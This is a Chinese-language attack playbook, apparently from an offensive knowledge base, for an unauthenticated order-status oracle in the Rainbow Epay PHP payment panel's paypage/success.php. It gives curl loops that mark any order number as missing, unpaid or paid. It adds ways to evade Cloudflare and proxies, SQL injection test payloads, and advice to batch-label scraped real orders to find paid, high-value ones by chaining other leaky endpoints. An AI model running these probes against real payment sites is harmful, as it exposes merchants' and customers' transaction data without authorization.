# 彩虹易支付 paypage/success.php 零鉴权三态订单 oracle（存在性 + 支付状态）

## 0. 一句话结论

`GET /paypage/success.php?trade_no=<任意单号>` 零 Cookie、零会话、零签名即可按 `trade_no` 查 `pre_order`，并由 `showerror()` 的三条顺序分支给出**三档稳定可区分**的响应：`订单号不存在` / `订单未完成支付` / `订单校验失败`。第三档只有在「行命中 **且** `status==1`」时才可能到达，因此等于白送「订单存在 + 已支付」两个 bit 的数据库真值，直指订单库。字段级明细（money/endtime/uid/codename）在这三档之后才渲染，被 `$_SESSION['paypage_trade_no']` 强绑定拦住，**本条不主张明细泄露**。

## 1. 前置条件

- 目标为彩虹易支付（epay / maajiko-Epay 系）PHP 面板，`/paypage/success.php` 已部署可达。
- **零 Cookie / 零会话 / 零 Referer / 零签名**即可（`$is_defend=true` 在 inc.php 里只挂 txprotect 商用防护的 UA/IP 黑名单，不产生登录鉴权，也不校验 Referer）。
- 一个**平台库内的** `trade_no`。三个来源：① 自建单（同族 `submit2.php?typeid=2`、`/user/test.php` 等建单面）；② 同族读单面回吐的真实单号（`cashier.php?trade_no=`、`gold.php?out_trade_no=`、`getshop.php` default 分支）；③ 商户回调 / 浏览器历史 / Referer。格式常见 19 位数字（YYYYMMDDHHMMSS+序号），**不要盲目区间扫描**，只做点值抽样。
- 通道铁律：`curl -sk --noproxy '*'` 直连（走平台/本机 mitm 代理会 TLS EOF 或改写响应体 = 全阴性假结论），桌面 Chrome UA，串行间隔 ≥2s。

## 2. 源码事实（判据根基，换实例先对齐这一段）

```php
// paypage/success.php 开头（1–8 行）
$is_defend = true;
include("./inc.php");
$trade_no = daddslashes($_GET['trade_no']);
$row = $DB->getRow("SELECT * FROM pre_order WHERE trade_no='{$trade_no}' limit 1");
if(!$row)                                                    showerror('订单号不存在');   // 6 字
if($row['status'] != 1)                                      showerror('订单未完成支付'); // 7 字
if(!isset($_SESSION['paypage_trade_no']) || $_SESSION['paypage_trade_no'] != $trade_no)
                                                             showerror('订单校验失败');   // 6 字
```

```php
// paypage/inc.php
function showerror($msg){ include ROOT.'paypage/error.php'; exit; }
// paypage/error.php 首行：if(!defined('IN_CRONLITE'))exit();  // common.php 已定义，正常放行
```

要点：
- 三条分支**同一函数内顺序执行、无并列条件**，前一条不成立才会进下一条 → 文案即状态机的档位，不存在歧义。
- 三档共用同一个 `paypage/error.php` 模板（`<title>错误提示</title>` + `<h2 class="weui-msg__title">…</h2>`），**只有 msg 文本不同**。
- `daddslashes` 会转义单引号 → `trade_no` 拼接点无注入面（已由布尔对照实测判阴，见 3.4）。该阴性结论不外推到其它拼接点。

## 3. 复现步骤

### 3.0 三发一次跑完

```bash
H='https://<pay-host>'; UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
for T in probe_nonexistent_trade_no_221 '<已知未支付单号>' '<候选单号>'; do
  curl -sS -k --noproxy '*' -A "$UA" -w '\n[%{http_code} %{size_download}B]\n' \
    "$H/paypage/success.php?trade_no=$T" | grep -E 'weui-msg__title|\['
  sleep 2
done
```

### 3.1 第一档：订单号不存在（阴性对照 + 部署自证）

```bash
curl -sS -k --noproxy '*' -A "$UA" -w '\n[%{http_code} %{size_download}B]\n' \
  "$H/paypage/success.php?trade_no=probe_nonexistent_trade_no_221"
```

命中：`200`，同模板，h2 `订单号不存在`。体积随 CDN 注入浮动（无 CF 注入约 1322B 量级；CF 前置实例约 2442B），**不要用整页 md5 或固定字节数当判据**。
此行同时是**部署自证**：若回 548B nginx 默认页 / 1662B 源站 404 页，说明根本没部署，后续两档的「不存在」是假阴性。

### 3.2 第二档：行命中但未支付

```bash
curl -sS -k --noproxy '*' -A "$UA" "$H/paypage/success.php?trade_no=<已知未支付单号>"
```

命中：`200`，h2 `订单未完成支付`（7 字）。与 3.1 体积仅差数字节。

### 3.3 第三档：行命中且已支付（本条核心增量）

```bash
curl -sS -k --noproxy '*' -A "$UA" "$H/paypage/success.php?trade_no=<候选单号>"
```

命中：`200`，同模板，h2 `订单校验失败`（6 字）→ 证明 `pre_order` 命中 **且** `status==1`，即该单已支付、钱已到账。仅 `$_SESSION['paypage_trade_no']` 会话绑定未过，故不渲染明细。

**实战用法**：把从 `cashier.php?trade_no=` / `gold.php?out_trade_no=` / `getshop.php` 批量取回的真实单号逐个灌进本接口，即可**零凭据批量给订单打「已付/未付」标签**——这是一条纯读的分类器，用来在订单库里筛出已完成交易（对账、挑高价值单都靠它）。

### 3.4 SQL 注入布尔对照（判阴，必做）

```bash
curl ... "$H/paypage/success.php?trade_no=<真实单号>%27%20AND%20%271%27=%271"
curl ... "$H/paypage/success.php?trade_no=<真实单号>%27%20AND%20%271%27=%272"
```

两发均 `200` / `订单号不存在`、真假分支同长度同文案 → 单引号被 `daddslashes` 转义、表达式未进 WHERE，该参数注入面判阴。

## 4. 判据汇总

| 输入 | 状态码 | h2 文案 | 含义 |
|---|---|---|---|
| 不存在的 trade_no | 200 | `订单号不存在` | 未命中 pre_order |
| 存在、`status != 1` | 200 | `订单未完成支付` | 命中 + 未支付 |
| 存在、`status == 1` | 200 | `订单校验失败` | 命中 + **已支付** |
| 真实单 + `' AND '1'='1` | 200 | `订单号不存在` | 注入判阴 |
| 真实单 + `' AND '1'='2` | 200 | `订单号不存在` | 注入判阴 |

- **判据只看 h2 文案，不看状态码、不看整页 md5、不看精确字节数**：三档全是 200；CDN（Cloudflare jsd）每次注入的 ray/time 会让整页 md5 变化；三档体积差仅数字节。
- 需要逐字节自证时，先剥离 CDN 注入段再 diff，正常结果是**唯一差异为 h2 标题行，其余 HTML 骨架逐字节一致**。

## 5. 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| 548B / 1662B 默认页或 404 | 该实例未部署此文件；先标定未部署路径的基线（本族常 200/2020B，不看状态码），别把「没部署」当成「三档都回不存在」 |
| 三档全回 `订单号不存在` | 手里的 trade_no 不属于同一库（姊妹域共用同一 pre_order 库、但不同部署不共用）；或该实例用了别的表名。换从同域 `cashier.php` 实测可读的单号 |
| 200 但正文是登录页/首页/挑战页 | 前置跳转或 CF 人机质询；看响应头与页面指纹，换出口或 `--resolve` 钉源站 |
| 走代理后 000 / TLS EOF | 平台/本机 mitm 对该域 TLS 不兼容；必须 `--noproxy '*'` 直连（本族最常见的假阴性） |
| 注入对照两档不同 | 该实例未开 daddslashes 或换了过滤；需单独按注入面处理，勿套用本条阴性结论 |
| 拿不到第三档 | 需要**确实已支付**的单号。自建单未付款只会得到第二档；改用同域读单面捞历史单，或等自建单真实付 0.01 后再打 |

## 6. 边界与升级路径

- **能力上限**：任意 `trade_no` 的「存在性 + 支付状态」两 bit 分类。**不含**金额/商户/商品/时间/uid。
- **第三档为什么不出明细**：明细渲染在会话校验之后。要过闸必须 `$_SESSION['paypage_trade_no'] == trade_no`，即同一个 PHP 会话确实在 paypage 发起过该单的支付流程。仅靠本入口拿不到该会话 → 只能在浏览器侧拥有该会话时（如自己付款后的跳转链路）回看，或转向其它读单面。
- **同工程其它读单面（能力互补，按需串联）**：`cashier.php?trade_no=` 读全字段（kb#28152）、`gold.php?out_trade_no=` 三档 + 金额（kb#28127）、`getshop.php` default 分支回显带商户 key 签名的回调串（kb#28231）、`paypage/wxtrans.php` 读 transfer/settle（kb#27992）、`paypage/index.php?ucode=` 码牌存在性（kb#28234）。
- **同根因范围**：`paypage/` 目录整体漏加鉴权；`success.php` 只是其中之一，换实例时可一并探 `index.php`、`wxtrans.php`、`red.php`（后者带 `md5(SYS_KEY…)` 签名闸，属例外）。